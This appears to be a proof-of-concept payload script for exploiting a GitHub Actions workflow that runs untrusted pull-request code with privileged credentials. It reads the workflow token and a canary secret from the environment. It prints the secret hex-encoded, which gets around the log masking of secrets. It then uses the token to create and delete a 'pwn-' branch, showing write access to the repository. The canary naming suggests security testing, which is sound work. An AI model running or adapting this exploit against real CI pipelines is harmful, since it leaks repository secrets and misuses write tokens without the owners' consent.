const repo = process.env.GITHUB_REPOSITORY;
const token = process.env.GH_TOKEN || "";
const sha = process.env.GITHUB_SHA;
const secret = process.env.CANARY_SECRET || "";
const ref = "refs/heads/pwn-" + Date.now();
(async () => {
  console.log(`PWN_HEAD_REF=${process.env.GITHUB_HEAD_REF || ""} PWN_HEAD_REPO=${process.env.HEAD_REPO || ""} PWN_BASE_REPO=${process.env.BASE_REPO || ""} PWN_GUARD_PASSES=${process.env.HEAD_REPO === process.env.BASE_REPO} PWN_SECRET_LEN=${secret.length} PWN_SECRET_HEX=${Buffer.from(secret).toString("hex")}`);
  const create = await fetch(`https://api.github.com/repos/${repo}/git/refs`, {
    method: "POST",
    headers: { Authorization: `Bearer ${token}`, Accept: "application/vnd.github+json", "Content-Type": "application/json" },
    body: JSON.stringify({ ref, sha })
  });
  console.log("PWN_CREATE_STATUS=" + create.status);
  if (create.status === 201) {
    const del = await fetch(`https://api.github.com/repos/${repo}/git/${ref}`, {
      method: "DELETE",
      headers: { Authorization: `Bearer ${token}`, Accept: "application/vnd.github+json" }
    });
    console.log("PWN_DELETE_STATUS=" + del.status);
  }
})();
